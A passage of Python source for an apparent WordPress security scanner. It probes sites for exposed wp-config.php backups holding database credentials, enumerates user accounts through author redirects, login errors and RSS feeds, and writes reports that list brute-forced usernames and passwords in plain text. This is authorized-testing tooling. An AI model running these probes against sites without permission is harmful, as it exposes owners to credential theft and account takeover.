            self.base_url + '/.wp-config.php',
            self.base_url + '/wp-config.php.bk',
            self.base_url + '/wp-config.php.back',
            self.base_url + '/wp-config.php.orig',
            self.base_url + '/wp-config.php.copy'
        ]
        
        for config_url in config_urls:
            response = self.safe_request(config_url)
            if response and response.status_code == 200:
                # Check if it contains WordPress configuration
                wp_config_indicators = [
                    'DB_NAME', 'DB_USER', 'DB_PASSWORD', 'DB_HOST',
                    'define(', 'WP_DEBUG', 'table_prefix',
                    'AUTH_KEY', 'SECURE_AUTH_KEY', 'LOGGED_IN_KEY',
                    'NONCE_KEY', 'AUTH_SALT', 'SECURE_AUTH_SALT'
                ]
                
                found_indicators = 0
                for indicator in wp_config_indicators:
                    if indicator in response.text:
                        found_indicators += 1
                
                if found_indicators >= 3:  # At least 3 config indicators
                    self.print_result("CRITICAL",
                                     "wp-config.php file exposed!",
                                     config_url,
                                     "CRITICAL: Database credentials may be exposed")
                    self.add_critical_issue("wp-config.php file exposed", config_url)
                    
                    # Extract and show sample (without sensitive data)
                    sample = response.text[:500]
                    # Mask potential passwords
                    sample = re.sub(r"DB_PASSWORD'.*?'(.*?)'", r"DB_PASSWORD', '***MASKED***')", sample)
                    self.print_result("INFO", "Sample of exposed content:", "", sample)
                    return
        
        self.print_result("SUCCESS", "wp-config.php not publicly accessible")
    
    def test_user_enumeration(self):
        """Test for user enumeration vulnerabilities"""
        self.print_test_header("User Enumeration", "Testing for user discovery methods")
        
        discovered_users = []
        
        # Method 1: Author archives
        self.print_result("INFO", "Testing author enumeration via ?author parameter")
        for i in range(1, 11):  # Check first 10 user IDs
            author_url = f"{self.base_url}/?author={i}"
            response = self.safe_request(author_url, allow_redirects=False)
            
            if response and response.status_code == 301:
                location = response.headers.get('Location', '')
                if location and ('author' in location or 'user' in location):
                    # Extract username from redirect location
                    if '/' in location:
                        parts = location.rstrip('/').split('/')
                        username = parts[-1] if parts[-1] else parts[-2]
                        if username and username not in discovered_users and username.isalnum():
                            discovered_users.append(username)
                            self.print_result("FAILED",
                                             f"User enumeration via author parameter: user {i}",
                                             author_url,
                                             f"Username discovered: {username}")
        
        # Method 2: REST API (already tested in test_rest_api_security)
        
        # Method 3: Login page errors
        self.print_result("INFO", "Testing username enumeration via login errors")
        login_url = self.base_url + self.wp_paths['login']
        
        # Test with invalid username
        test_data = {
            'log': 'nonexistentuser12345xyz',
            'pwd': 'wrongpassword12345xyz',
            'wp-submit': 'Log In',
            'redirect_to': self.base_url + self.wp_paths['admin']
        }
        
        response = self.safe_request(login_url, method="POST", data=test_data)
        if response and 'Invalid username' in response.text:
            self.print_result("FAILED",
                             "Username enumeration via login errors",
                             login_url,
                             "Attackers can determine valid usernames via error messages")
        
        # Method 4: oEmbed user discovery
        self.print_result("INFO", "Testing oEmbed endpoint")
        oembed_url = f"{self.base_url}/wp-json/oembed/1.0/embed"
        response = self.safe_request(oembed_url)
        if response and response.status_code == 200:
            try:
                data = response.json()
                if 'author_name' in data or 'author_url' in data:
                    self.print_result("WARNING",
                                     "oEmbed endpoint exposes author information",
                                     oembed_url,
                                     "May expose user information")
            except:
                pass
        
        # Method 5: RSS feed user discovery
        self.print_result("INFO", "Testing RSS feeds for user information")
        rss_urls = [
            f"{self.base_url}/feed/",
            f"{self.base_url}/comments/feed/",
            f"{self.base_url}/feed/rss/"
        ]
        
        for rss_url in rss_urls:
            response = self.safe_request(rss_url)
            if response and response.status_code == 200:
                # Look for author tags in RSS
                author_patterns = [
                    r'<dc:creator>(.*?)</dc:creator>',
                    r'<author>(.*?)</author>',
                    r'<wp:author>(.*?)</wp:author>'
                ]
                
                for pattern in author_patterns:
                    matches = re.findall(pattern, response.text)
                    for match in matches:
                        if match and match not in discovered_users:
                            discovered_users.append(match)
                            self.print_result("WARNING",
                                             f"User found in RSS feed: {match}",
                                             rss_url,
                                             "User information exposed in RSS feed")
        
        # Summary
        if discovered_users:
            self.print_result("CRITICAL",
                             f"Total {len(discovered_users)} users discovered via enumeration",
                             "",
                             f"Users: {', '.join(discovered_users[:5])}" + 
                             (f" and {len(discovered_users)-5} more" if len(discovered_users) > 5 else ""))
            self.add_critical_issue(f"User enumeration - {len(discovered_users)} users discovered", "")
        else:
            self.print_result("SUCCESS", "No user enumeration vulnerabilities detected")
    
    def generate_report(self):
        """Generate comprehensive security report"""
        self.print_test_header("Generating Report", "Creating security assessment report")
        
        # Calculate security score
        self.calculate_security_score()
        
        # Generate recommendations
        self.generate_recommendations()
        
        # Save report
        self.save_complete_report()
        
        # Display summary
        self.display_summary()
    
    def calculate_security_score(self):
        """Calculate overall security score"""
        total_possible = 100
        score = total_possible
        
        # Deduct for critical issues (15 points each)
        score -= len(self.results["critical_issues"]) * 15
        
        # Deduct for failed tests (5 points each)
        score -= self.stats["failed"] * 5
        
        # Deduct for warnings (2 points each)
        score -= self.stats["warnings"] * 2
        
        # Add bonus for passed tests (1 point each, max 10)
        bonus = min(self.stats["passed"], 10)
        score += bonus
        
        # Ensure score is within reasonable bounds
        score = max(10, min(100, score))
        
        self.results["security_score"] = round(score, 1)
        
        # Calculate grade
        if score >= 90:
            grade = "A+"
        elif score >= 80:
            grade = "A"
        elif score >= 70:
            grade = "B"
        elif score >= 60:
            grade = "C"
        elif score >= 50:
            grade = "D"
        else:
            grade = "F"
        
        self.results["security_grade"] = grade
        self.print_result("INFO", f"Security Score: {score}% ({grade})")
    
    def generate_recommendations(self):
        """Generate security recommendations based on findings"""
        recommendations = []
        
        # Critical issues
        if self.results["critical_issues"]:
            critical_count = len(self.results["critical_issues"])
            recommendations.append({
                "priority": "CRITICAL",
                "recommendation": f"Immediately address {critical_count} critical issue(s)",
                "action": "Review and fix all critical vulnerabilities from the report",
                "impact": "HIGH"
            })
        
        # Brute force findings
        if self.results["brute_force_results"]["successful_logins"]:
            cred_count = len(self.results["brute_force_results"]["successful_logins"])
            recommendations.append({
                "priority": "CRITICAL",
                "recommendation": f"Change {cred_count} compromised password(s) immediately",
                "action": "Use strong, unique passwords and enable Two-Factor Authentication (2FA)",
                "impact": "CRITICAL"
            })
        
        if not self.results["brute_force_results"]["rate_limiting"]:
            recommendations.append({
                "priority": "HIGH",
                "recommendation": "Implement login attempt limiting",
                "action": "Install Wordfence, Sucuri, or iThemes Security plugin",
                "impact": "HIGH"
            })
        
        # Security headers
        if any("header missing" in str(self.results["security_tests"].get("information_disclosure", []))):
            recommendations.append({
                "priority": "MEDIUM",
                "recommendation": "Implement missing security headers",
                "action": "Add headers to .htaccess or web server configuration",
                "impact": "MEDIUM"
            })
        
        # WordPress updates
        if self.results["wordpress_info"]["version"]:
            recommendations.append({
                "priority": "HIGH",
                "recommendation": "Keep WordPress core updated",
                "action": "Update to latest WordPress version",
                "impact": "HIGH"
            })
        
        # Backup strategy
        recommendations.append({
            "priority": "MEDIUM",
            "recommendation": "Implement regular backups",
            "action": "Use UpdraftPlus or BackWPup plugin, store backups offsite",
            "impact": "MEDIUM"
        })
        
        # Security plugins
        recommendations.append({
            "priority": "MEDIUM",
            "recommendation": "Install WordPress security plugin",
            "action": "Consider Wordfence, Sucuri Security, or iThemes Security",
            "impact": "MEDIUM"
        })
        
        # File permissions
        recommendations.append({
            "priority": "LOW",
            "recommendation": "Check file permissions",
            "action": "Ensure wp-config.php is 400/440, directories 755, files 644",
            "impact": "LOW"
        })
        
        # Disable XML-RPC if not needed
        xmlrpc_response = self.safe_request(self.base_url + self.wp_paths['xmlrpc'])
        if xmlrpc_response and xmlrpc_response.status_code == 200:
            recommendations.append({
                "priority": "MEDIUM",
                "recommendation": "Disable XML-RPC if not needed",
                "action": "Add to .htaccess: <Files xmlrpc.php>Order Allow,Deny Deny from all</Files>",
                "impact": "MEDIUM"
            })
        
        self.results["recommendations"] = recommendations
    
    def save_complete_report(self):
        """Save complete report to file"""
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        
        # JSON report
        json_file = os.path.join(self.reports_dir, f"security_report_{timestamp}.json")
        try:
            # Prepare results for JSON serialization
            json_results = self.results.copy()
            
            # Convert any non-serializable objects
            def json_serializer(obj):
                if isinstance(obj, datetime):
                    return obj.isoformat()
                return str(obj)
            
            with open(json_file, 'w', encoding='utf-8') as f:
                json.dump(json_results, f, indent=4, ensure_ascii=False, default=json_serializer)
            self.print_result("SUCCESS", f"JSON report saved: {json_file}")
        except Exception as e:
            self.print_result("FAILED", f"Error saving JSON report: {str(e)}")
        
        # HTML report
        html_file = os.path.join(self.reports_dir, f"security_report_{timestamp}.html")
        self.generate_html_report(html_file)
        
        # Text report
        txt_file = os.path.join(self.reports_dir, f"security_report_{timestamp}.txt")
        self.generate_text_report(txt_file)
        
        # Markdown report
        md_file = os.path.join(self.reports_dir, f"security_report_{timestamp}.md")
        self.generate_markdown_report(md_file)
    
    def generate_html_report(self, filename):
        """Generate HTML report"""
        try:
            # Prepare data
            score = self.results.get("security_score", 0)
            grade = self.results.get("security_grade", "N/A")
            
            if score >= 80:
                score_class = "score-good"
                score_emoji = "🟢"
            elif score >= 60:
                score_class = "score-medium"
                score_emoji = "🟡"
            else:
                score_class = "score-poor"
                score_emoji = "🔴"
            
            with open(filename, 'w', encoding='utf-8') as f:
                f.write(f"""<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>WordPress Security Report</title>
    <style>
        body {{
            font-family: 'Segoe UI', Tahoma, Geneva, Verdana, sans-serif;
            margin: 0;
            padding: 20px;
            background: linear-gradient(135deg, #667eea 0%, #764ba2 100%);
            min-height: 100vh;
        }}
        .container {{
            max-width: 1200px;
            margin: 0 auto;
            background: white;
            padding: 30px;
            border-radius: 15px;
            box-shadow: 0 20px 40px rgba(0,0,0,0.1);
        }}
        h1 {{
            color: #333;
            border-bottom: 4px solid #4CAF50;
            padding-bottom: 15px;
            margin-bottom: 30px;
            font-size: 2.5em;
        }}
        h2 {{
            color: #555;
            margin-top: 40px;
            border-left: 5px solid #4CAF50;
            padding-left: 15px;
            background: #f9f9f9;
            padding: 10px 15px;
            border-radius: 0 5px 5px 0;
        }}
        h3 {{
            color: #666;
            margin-top: 25px;
            padding-bottom: 5px;
            border-bottom: 2px solid #eee;
        }}
        .critical {{ color: #dc3545; font-weight: bold; background: #ffe6e6; padding: 2px 8px; border-radius: 3px; }}
        .warning {{ color: #ff9800; font-weight: bold; background: #fff3e0; padding: 2px 8px; border-radius: 3px; }}
        .success {{ color: #28a745; font-weight: bold; background: #e8f5e9; padding: 2px 8px; border-radius: 3px; }}
        .info {{ color: #17a2b8; font-weight: bold; background: #e3f2fd; padding: 2px 8px; border-radius: 3px; }}
        
        .stat-box {{
            background: linear-gradient(135deg, #f5f7fa 0%, #c3cfe2 100%);
            border: 2px solid #dee2e6;
            border-radius: 10px;
            padding: 25px;
            margin: 20px 0;
            text-align: center;
        }}
        
        .score-container {{
            display: flex;
            align-items: center;
            justify-content: center;
            gap: 30px;
            margin: 30px 0;
        }}
        
        .score-circle {{
            width: 150px;
            height: 150px;
            border-radius: 50%;
            display: flex;
            align-items: center;
            justify-content: center;
            font-size: 2.5em;
            font-weight: bold;
            color: white;
            background: {'#28a745' if score >= 80 else '#ffc107' if score >= 60 else '#dc3545'};
            box-shadow: 0 10px 20px rgba(0,0,0,0.2);
        }}
        
        table {{
            width: 100%;
            border-collapse: collapse;
            margin: 20px 0;
            box-shadow: 0 2px 5px rgba(0,0,0,0.1);
        }}
        th, td {{
            padding: 15px;
            text-align: left;
            border-bottom: 1px solid #ddd;
        }}
        th {{
            background-color: #4CAF50;
            color: white;
            font-weight: 600;
        }}
        tr:hover {{
            background-color: #f5f5f5;
            transition: background-color 0.3s;
        }}
        
        .timestamp {{
            color: #6c757d;
            font-size: 0.9em;
            font-style: italic;
        }}
        
        .badge {{
            display: inline-block;
            padding: 3px 8px;
            border-radius: 12px;
            font-size: 0.8em;
            font-weight: bold;
            margin-left: 10px;
        }}
        
        .badge-critical {{ background: #dc3545; color: white; }}
        .badge-high {{ background: #ff9800; color: white; }}
        .badge-medium {{ background: #ffc107; color: black; }}
        .badge-low {{ background: #17a2b8; color: white; }}
        
        .section {{
            margin-bottom: 40px;
            padding-bottom: 20px;
            border-bottom: 1px solid #eee;
        }}
        
        .credential-box {{
            background: #fff8e1;
            border: 1px solid #ffd54f;
            border-radius: 5px;
            padding: 15px;
            margin: 10px 0;
        }}
        
        footer {{
            margin-top: 50px;
            text-align: center;
            color: #6c757d;
            border-top: 1px solid #dee2e6;
            padding-top: 20px;
            font-size: 0.9em;
        }}
        
        .print-button {{
            background: #4CAF50;
            color: white;
            border: none;
            padding: 10px 20px;
            border-radius: 5px;
            cursor: pointer;
            float: right;
            margin-top: -60px;
        }}
        
        .print-button:hover {{
            background: #45a049;
        }}
        
        @media print {{
            .print-button {{ display: none; }}
            body {{ background: white; }}
            .container {{ box-shadow: none; }}
        }}
    </style>
</head>
<body>
    <div class="container">
        <button class="print-button" onclick="window.print()">🖨️ Print Report</button>
        
        <h1>🔒 WordPress Security Assessment Report</h1>
        <div class="timestamp">Generated: {datetime.now().strftime("%Y-%m-%d %H:%M:%S")}</div>
        
        <div class="section">
            <h2>📊 Executive Summary</h2>
            <div class="stat-box">
                <div class="score-container">
                    <div class="score-circle">
                        {score}%
                    </div>
                    <div>
                        <h3>Security Grade: {grade} {score_emoji}</h3>
                        <p><strong>Target URL:</strong> {self.base_url}</p>
                        <p><strong>Scan Duration:</strong> {self.results['scan_info']['duration']:.1f} seconds</p>
                        <p><strong>WordPress Version:</strong> {self.results['wordpress_info']['version'] or 'Not detected'}</p>
                    </div>
                </div>
            </div>
        </div>
        
        <div class="section">
            <h2>📈 Test Statistics</h2>
            <table>
                <tr>
                    <th>Test Type</th>
                    <th>Count</th>
                    <th>Status</th>
                </tr>
                <tr>
                    <td>Total Tests</td>
                    <td>{self.stats['total_tests']}</td>
                    <td>📋</td>
                </tr>
                <tr>
                    <td>Tests Passed</td>
                    <td>{self.stats['passed']}</td>
                    <td class="success">✅ Passed</td>
                </tr>
                <tr>
                    <td>Tests Failed</td>
                    <td>{self.stats['failed']}</td>
                    <td class="warning">⚠️ Failed</td>
                </tr>
                <tr>
                    <td>Critical Issues</td>
                    <td>{self.stats['critical']}</td>
                    <td class="critical">🔥 Critical</td>
                </tr>
                <tr>
                    <td>Warnings</td>
                    <td>{self.stats['warnings']}</td>
                    <td class="warning">⚠️ Warning</td>
                </tr>
            </table>
        </div>""")
                
                # Critical Issues Section
                f.write(f"""
        <div class="section">
            <h2>🚨 Critical Issues ({len(self.results['critical_issues'])})</h2>""")
                
                if self.results["critical_issues"]:
                    f.write("""
            <table>
                <tr>
                    <th>Issue</th>
                    <th>URL</th>
                    <th>Time</th>
                </tr>""")
                    
                    for issue in self.results["critical_issues"][:15]:  # Limit to 15
                        f.write(f"""
                <tr>
                    <td class="critical">🔥 {html.escape(issue['issue'][:100])}</td>
                    <td><a href="{html.escape(issue['url'])}" target="_blank">{html.escape(issue['url'][:50])}...</a></td>
                    <td class="timestamp">{issue['timestamp'][11:19] if 'timestamp' in issue else 'N/A'}</td>
                </tr>""")
                    
                    f.write("""
            </table>""")
                    if len(self.results["critical_issues"]) > 15:
                        f.write(f"""
            <p class="info">... and {len(self.results['critical_issues']) - 15} more critical issues</p>""")
                else:
                    f.write("""
            <p class="success">✅ No critical issues found! Excellent security posture.</p>""")
                
                f.write("""
        </div>""")
                
                # Authentication Findings Section
                f.write(f"""
        <div class="section">
            <h2>🔑 Authentication Findings</h2>""")
                
                if self.results["brute_force_results"]["successful_logins"]:
                    f.write(f"""
            <p class="critical">Found {len(self.results['brute_force_results']['successful_logins'])} valid credentials!</p>
            <div class="credential-box">""")
                    
                    for i, cred in enumerate(self.results["brute_force_results"]["successful_logins"][:5], 1):
                        parts = cred.split(':')
                        if len(parts) >= 2:
                            username, password = parts[0], parts[1]
                            f.write(f"""
                <p><strong>{i}. Username:</strong> <span class="critical">{html.escape(username)}</span><br>
                   <strong>Password:</strong> <span class="critical">{html.escape(password)}</span></p>""")
                    
                    if len(self.results["brute_force_results"]["successful_logins"]) > 5:
                        f.write(f"""
                <p class="info">... and {len(self.results['brute_force_results']['successful_logins']) - 5} more credentials</p>""")
                    
                    f.write("""
            </div>""")
                else:
                    f.write("""
            <p class="success">✅ No valid credentials found during brute force testing.</p>""")
                
                f.write(f"""
            <p><strong>Brute Force Statistics:</strong></p>
            <ul>
                <li>Total Attempts: {self.results['brute_force_results']['attempts']}</li>
                <li>Failed Logins: {self.results['brute_force_results']['failed_logins']}</li>
                <li>Rate Limiting: {'✅ Enabled' if self.results['brute_force_results']['rate_limiting'] else '❌ Disabled'}</li>
            </ul>
        </div>""")
                
                # Recommendations Section
                f.write("""
        <div class="section">
            <h2>💡 Recommendations</h2>""")
                
                if self.results["recommendations"]:
                    f.write("""
            <table>
                <tr>
                    <th>Priority</th>
                    <th>Recommendation</th>
                    <th>Action</th>
                    <th>Impact</th>
                </tr>""")
                    
                    for rec in self.results["recommendations"][:15]:  # Limit to 15
                        priority_class = {
                            "CRITICAL": "badge-critical",
                            "HIGH": "badge-high",
                            "MEDIUM": "badge-medium",
                            "LOW": "badge-low"
                        }.get(rec.get("priority", "MEDIUM"), "badge-medium")
                        
                        f.write(f"""
                <tr>
                    <td><span class="badge {priority_class}">{rec.get('priority', 'MEDIUM')}</span></td>
                    <td>{html.escape(rec.get('recommendation', ''))}</td>
                    <td>{html.escape(rec.get('action', ''))}</td>
                    <td>{html.escape(rec.get('impact', 'MEDIUM'))}</td>
                </tr>""")
                    
                    f.write("""
            </table>""")
                else:
                    f.write("""
            <p class="info">No specific recommendations available.</p>""")
                
                f.write("""
        </div>""")
                
                # Detailed Findings Section
                f.write("""
        <div class="section">
            <h2>📝 Detailed Findings</h2>""")
                
                # WordPress Information
                f.write(f"""
            <h3>WordPress Information</h3>
            <ul>
                <li><strong>WordPress Detected:</strong> {'✅ Yes' if self.results['wordpress_info']['detected'] else '❌ No'}</li>
                <li><strong>Version:</strong> {self.results['wordpress_info']['version'] or 'Not detected'}</li>
                <li><strong>Users Found:</strong> {len(self.results['wordpress_info']['users'])} users</li>
            </ul>""")
                
                # Security Tests Summary
                f.write("""
            <h3>Security Tests Summary</h3>""")
                
                categories = [
                    ("authentication_tests", "🔐 Authentication Tests"),
                    ("authorization_tests", "👮 Authorization Tests"),
                    ("injection_tests", "💉 Injection Tests"),
                    ("information_disclosure", "📄 Information Disclosure"),
                    ("misconfiguration_tests", "⚙️ Misconfiguration Tests"),
                    ("vulnerability_checks", "🛡️ Vulnerability Checks")
                ]
                
                for key, title in categories:
                    items = self.results["security_tests"].get(key, [])
                    if items:
                        f.write(f"""
            <h4>{title} ({len(items)})</h4>
            <ul>""")
                        for item in items[:5]:  # Limit to 5 per category
                            f.write(f"""
                <li>{html.escape(str(item)[:150])}</li>""")
                        if len(items) > 5:
                            f.write(f"""
                <li class="info">... and {len(items) - 5} more findings</li>""")
                        f.write("""
            </ul>""")
                
                f.write("""
        </div>
        
        <div class="section">
            <h2>🛠️ Scan Configuration</h2>
            <ul>
                <li><strong>Tool Version:</strong> WordPress Security Tester v4.0</li>
                <li><strong>Scan Start:</strong> {}</li>
                <li><strong>Scan End:</strong> {}</li>
                <li><strong>Request Delay:</strong> {} seconds</li>
                <li><strong>Timeout:</strong> {} seconds</li>
            </ul>
        </div>
        
        <footer>
            <p>Generated by WordPress Security Tester v4.0 | Enhanced Security Scanner</p>
            <p>Scan completed: {}</p>
            <p><strong>Disclaimer:</strong> This report is for authorized security testing only. 
            Unauthorized testing is illegal.</p>
        </footer>
    </div>
    
    <script>
        // Add interactivity
        document.addEventListener('DOMContentLoaded', function() {{
            // Make table rows clickable
            const tableRows = document.querySelectorAll('tbody tr');
            tableRows.forEach(row => {{
                row.addEventListener('click', function() {{
                    this.classList.toggle('selected');
                }});
            }});
            
            // Add copy to clipboard for credentials
            const credentials = document.querySelectorAll('.credential-box p');
            credentials.forEach(cred => {{
                cred.addEventListener('click', function() {{
                    const text = this.innerText;
                    navigator.clipboard.writeText(text).then(() => {{
                        const originalText = this.innerHTML;
                        this.innerHTML = '✓ Copied to clipboard!';
                        setTimeout(() => {{
                            this.innerHTML = originalText;
                        }}, 2000);
                    }});
                }});
                cred.style.cursor = 'pointer';
                cred.title = 'Click to copy';
            }});
            
            // Highlight critical items
            const criticalItems = document.querySelectorAll('.critical');
            criticalItems.forEach(item => {{
                item.addEventListener('mouseover', function() {{
                    this.style.transform = 'scale(1.02)';
                    this.style.transition = 'transform 0.2s';
                }});
                item.addEventListener('mouseout', function() {{
                    this.style.transform = 'scale(1)';
                }});
            }});
        }});
    </script>
</body>
</html>""".format(
                    self.results["scan_info"]["start_time"][:19].replace('T', ' '),
                    self.results["scan_info"]["end_time"][:19].replace('T', ' '),
                    self.delay,
                    self.timeout,
                    datetime.now().strftime("%Y-%m-%d %H:%M:%S")
                ))
            
            self.print_result("SUCCESS", f"HTML report saved: {filename}")
            
        except Exception as e:
            self.print_result("FAILED", f"Error generating HTML report: {str(e)}")
    
    def generate_text_report(self, filename):
        """Generate text report"""
        try:
            with open(filename, 'w', encoding='utf-8') as f:
                f.write("=" * 80 + "\n")
                f.write("WORDPRESS SECURITY ASSESSMENT REPORT\n")
                f.write("=" * 80 + "\n\n")
                
                f.write(f"Target URL: {self.base_url}\n")
                f.write(f"Scan Date: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
                f.write(f"Security Score: {self.results['security_score']}% ({self.results.get('security_grade', 'N/A')})\n")
                f.write(f"Scan Duration: {self.results['scan_info']['duration']:.1f} seconds\n")
                f.write(f"WordPress Version: {self.results['wordpress_info']['version'] or 'Not detected'}\n")
                f.write("\n" + "=" * 80 + "\n\n")
                
                # Statistics
                f.write("SCAN STATISTICS\n")
                f.write("-" * 40 + "\n")
                f.write(f"Total Tests: {self.stats['total_tests']}\n")
                f.write(f"Tests Passed: {self.stats['passed']}\n")
                f.write(f"Tests Failed: {self.stats['failed']}\n")
                f.write(f"Tests Warning: {self.stats['warnings']}\n")
                f.write(f"Critical Issues: {self.stats['critical']}\n")
                f.write("\n")
                
                # Critical Issues
                f.write("CRITICAL ISSUES\n")
                f.write("-" * 40 + "\n")
                if self.results["critical_issues"]:
                    for i, issue in enumerate(self.results["critical_issues"], 1):
                        f.write(f"{i}. {issue['issue']}\n")
                        f.write(f"   URL: {issue['url']}\n")
                        f.write(f"   Time: {issue.get('timestamp', 'N/A')}\n")
                        f.write("\n")
                else:
                    f.write("No critical issues found.\n")
                f.write("\n")
                
                # Authentication Results
                f.write("AUTHENTICATION FINDINGS\n")
                f.write("-" * 40 + "\n")
                if self.results["brute_force_results"]["successful_logins"]:
                    f.write("VALID CREDENTIALS FOUND:\n")
                    for i, cred in enumerate(self.results["brute_force_results"]["successful_logins"], 1):
                        f.write(f"{i}. {cred}\n")
                    f.write(f"\nTotal Attempts: {self.results['brute_force_results']['attempts']}\n")
                    f.write(f"Failed Logins: {self.results['brute_force_results']['failed_logins']}\n")
                    f.write(f"Rate Limiting: {'Enabled' if self.results['brute_force_results']['rate_limiting'] else 'Disabled'}\n")
                else:
                    f.write("No valid credentials found.\n")
                f.write("\n")
                
                # Recommendations
                f.write("RECOMMENDATIONS\n")
                f.write("-" * 40 + "\n")
                if self.results["recommendations"]:
                    for i, rec in enumerate(self.results["recommendations"], 1):
                        f.write(f"{i}. [{rec.get('priority', 'MEDIUM')}] {rec.get('recommendation', '')}\n")
                        f.write(f"   Action: {rec.get('action', '')}\n")
                        f.write(f"   Impact: {rec.get('impact', 'MEDIUM')}\n\n")
                else:
                    f.write("No specific recommendations.\n")
                f.write("\n")
                
                # Detailed Findings
                f.write("DETAILED FINDINGS\n")
                f.write("-" * 40 + "\n")
                for category, items in self.results["security_tests"].items():
                    if items:
                        f.write(f"\n{category.upper().replace('_', ' ')}:\n")
                        for item in items[:10]:  # Limit to 10 per category
                            f.write(f"  • {str(item)[:100]}\n")
                        if len(items) > 10:
                            f.write(f"  ... and {len(items) - 10} more findings\n")
                
                # Scan Info
                f.write("\nSCAN INFORMATION\n")
                f.write("-" * 40 + "\n")
                f.write(f"Start Time: {self.results['scan_info']['start_time']}\n")
                f.write(f"End Time: {self.results['scan_info']['end_time']}\n")
                f.write(f"Request Delay: {self.delay}s\n")
                f.write(f"Timeout: {self.timeout}s\n")
                f.write(f"User Agent: {self.user_agent[:50]}...\n")
                
                f.write("\n" + "=" * 80 + "\n")
                f.write("END OF REPORT\n")
                f.write("=" * 80 + "\n")
            
            self.print_result("SUCCESS", f"Text report saved: {filename}")
            
        except Exception as e:
            self.print_result("FAILED", f"Error generating text report: {str(e)}")
    
    def generate_markdown_report(self, filename):
        """Generate markdown report"""
        try:
            with open(filename, 'w', encoding='utf-8') as f:
                f.write(f"# WordPress Security Assessment Report\n\n")
                f.write(f"**Target URL:** `{self.base_url}`  \n")
                f.write(f"**Scan Date:** {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}  \n")
                f.write(f"**Security Score:** **{self.results['security_score']}%** ({self.results.get('security_grade', 'N/A')})  \n")
                f.write(f"**Scan Duration:** {self.results['scan_info']['duration']:.1f} seconds  \n\n")
                
                f.write("## 📊 Executive Summary\n\n")
                
                # Score badge
                score = self.results['security_score']
                if score >= 80:
                    score_badge = "🟢 EXCELLENT"
                elif score >= 60:
                    score_badge = "🟡 GOOD"
                else:
                    score_badge = "🔴 POOR"
                
                f.write(f"**Security Rating:** {score_badge}  \n")
                f.write(f"**WordPress Detected:** {'✅ Yes' if self.results['wordpress_info']['detected'] else '❌ No'}  \n")
                f.write(f"**WordPress Version:** `{self.results['wordpress_info']['version'] or 'Not detected'}`  \n\n")
                
                f.write("## 📈 Test Statistics\n\n")
                f.write("| Metric | Count |\n")
                f.write("|--------|-------|\n")
                f.write(f"| Total Tests | {self.stats['total_tests']} |\n")
                f.write(f"| ✅ Passed | {self.stats['passed']} |\n")
                f.write(f"| ⚠️ Failed | {self.stats['failed']} |\n")
                f.write(f"| 🔥 Critical | {self.stats['critical']} |\n")
                f.write(f"| ⚠️ Warnings | {self.stats['warnings']} |\n\n")
                
                # Critical Issues
                f.write("## 🚨 Critical Issues\n\n")
                if self.results["critical_issues"]:
                    for i, issue in enumerate(self.results["critical_issues"][:10], 1):
                        f.write(f"{i}. **{issue['issue']}**  \n")
                        f.write(f"   - URL: `{issue['url']}`  \n")
                        f.write(f"   - Time: {issue.get('timestamp', 'N/A')}  \n\n")
                    if len(self.results["critical_issues"]) > 10:
                        f.write(f"*... and {len(self.results['critical_issues']) - 10} more critical issues*  \n\n")
                else:
                    f.write("✅ **No critical issues found**  \n\n")
                
                # Authentication Findings
                f.write("## 🔑 Authentication Findings\n\n")
                if self.results["brute_force_results"]["successful_logins"]:
                    f.write("### 🔓 Valid Credentials Found\n\n")
                    f.write("| Username | Password |\n")
                    f.write("|----------|----------|\n")
                    for cred in self.results["brute_force_results"]["successful_logins"][:5]:
                        parts = cred.split(':')
                        if len(parts) >= 2:
                            f.write(f"| `{parts[0]}` | `{parts[1]}` |\n")
                    f.write(f"\n**Total found:** {len(self.results['brute_force_results']['successful_logins'])} credentials  \n")
                else:
                    f.write("✅ **No valid credentials found**  \n")
                
                f.write(f"\n**Brute Force Statistics:**  \n")
                f.write(f"- Total Attempts: {self.results['brute_force_results']['attempts']}  \n")
                f.write(f"- Failed Logins: {self.results['brute_force_results']['failed_logins']}  \n")
                f.write(f"- Rate Limiting: {'✅ Enabled' if self.results['brute_force_results']['rate_limiting'] else '❌ Disabled'}  \n\n")
                
                # Recommendations
                f.write("## 💡 Recommendations\n\n")
                if self.results["recommendations"]:
                    for i, rec in enumerate(self.results["recommendations"][:10], 1):
                        priority_emoji = {
                            "CRITICAL": "🔴",
                            "HIGH": "🟠",
                            "MEDIUM": "🟡",
                            "LOW": "🟢"
                        }.get(rec.get("priority", "MEDIUM"), "🟡")
                        
                        f.write(f"{i}. {priority_emoji} **{rec.get('priority', 'MEDIUM')}** - {rec.get('recommendation', '')}  \n")
                        f.write(f"   - **Action:** {rec.get('action', '')}  \n")
                        f.write(f"   - **Impact:** {rec.get('impact', 'MEDIUM')}  \n\n")
                else:
                    f.write("No specific recommendations available.\n\n")
                
                # Detailed Findings
                f.write("## 📝 Detailed Findings\n\n")
                
                categories = [
                    ("authentication_tests", "🔐 Authentication Tests"),
                    ("authorization_tests", "👮 Authorization Tests"),
                    ("injection_tests", "💉 Injection Tests"),
                    ("information_disclosure", "📄 Information Disclosure"),
                    ("misconfiguration_tests", "⚙️ Misconfiguration Tests")
                ]
                
                for key, title in categories:
                    items = self.results["security_tests"].get(key, [])
                    if items:
                        f.write(f"### {title}\n\n")
                        for item in items[:5]:
                            f.write(f"- {str(item)[:100]}  \n")
                        if len(items) > 5:
                            f.write(f"- *... and {len(items) - 5} more findings*  \n")
                        f.write("\n")
                
                # Footer
                f.write("---\n")
                f.write("*Generated by WordPress Security Tester v4.0*  \n")
                f.write(f"*Scan completed: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}*  \n")
                f.write("*For authorized security testing only*  \n")
            
            self.print_result("SUCCESS", f"Markdown report saved: {filename}")
            
        except Exception as e:
            self.print_result("FAILED", f"Error generating markdown report: {str(e)}")
    
    def display_summary(self):
        """Display scan summary in terminal"""
        print(f"\n{Fore.CYAN}{'='*80}")
        print(f"📊 SECURITY SCAN SUMMARY")
        print(f"{'='*80}{Style.RESET_ALL}")
        
        # Security Score with color
        score = self.results["security_score"]
        if score >= 80:
            score_color = Fore.GREEN
            rating = "EXCELLENT 🟢"
        elif score >= 60:
            score_color = Fore.YELLOW
            rating = "GOOD 🟡"
        elif score >= 40:
            score_color = Fore.YELLOW
